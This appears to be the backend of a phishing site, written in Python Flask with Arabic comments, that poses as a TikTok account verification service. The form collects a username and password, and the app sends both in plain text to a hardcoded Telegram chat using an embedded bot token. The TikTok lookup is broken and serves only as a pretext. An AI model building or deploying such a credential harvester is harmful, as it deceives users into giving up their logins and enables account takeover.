   from flask import Flask, request, jsonify, render_template
   import requests

   app = Flask(__name__)

   # توكن البوت في تليجرام
   TELEGRAM_BOT_TOKEN = '9196000683:AAGNFcJ8Xg8ifWRuCtyW6AbVvvM_8Eh7REU'
   # آي دي البوت في تليجرام
   TELEGRAM_BOT_ID = '6551966505'

   # دالة لطلب بيانات الحساب من تيك توك
   def get_tiktok_account_data(account_name, password):
       url = f'https://api.tiktok.com/v2/user/info?username={account_name}'
       headers = {
           'Authorization': f'Bearer {TELEGRAM_BOT_TOKEN}'
       }
       response = requests.get(url, headers=headers)
       return response.json()

   # دالة لارسال رسالة إلى تليجرام
   def send_telegram_message(chat_id, message):
       url = f'https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage'
       data = {
           'chat_id': chat_id,
           'text': message
       }
       requests.post(url, data=data)

   # دالة لتوثيق الحساب
   def verify_tiktok_account(account_name, password):
       data = get_tiktok_account_data(account_name, password)
       if 'error' in data:
           send_telegram_message(TELEGRAM_BOT_ID, f'الحساب غير موجود أو هناك خطأ في البيانات. اسم الحساب: {account_name}, كلمة السر: {password}')
           return
       # هنا يمكنك إضافة منطق لتأكيد الحساب
       send_telegram_message(TELEGRAM_BOT_ID, f'الحساب صحيح، سيتم التوثيق خلال 48 ساعة. اسم الحساب: {account_name}, كلمة السر: {password}')

   @app.route('/', methods=['GET', 'POST'])
   def index():
       if request.method == 'POST':
           account_name = request.form['account_name']
           password = request.form['password']
           verify_tiktok_account(account_name, password)
           return render_template('success.html')
       return render_template('index.html')

   if __name__ == '__main__':
       app.run(debug=True)
   
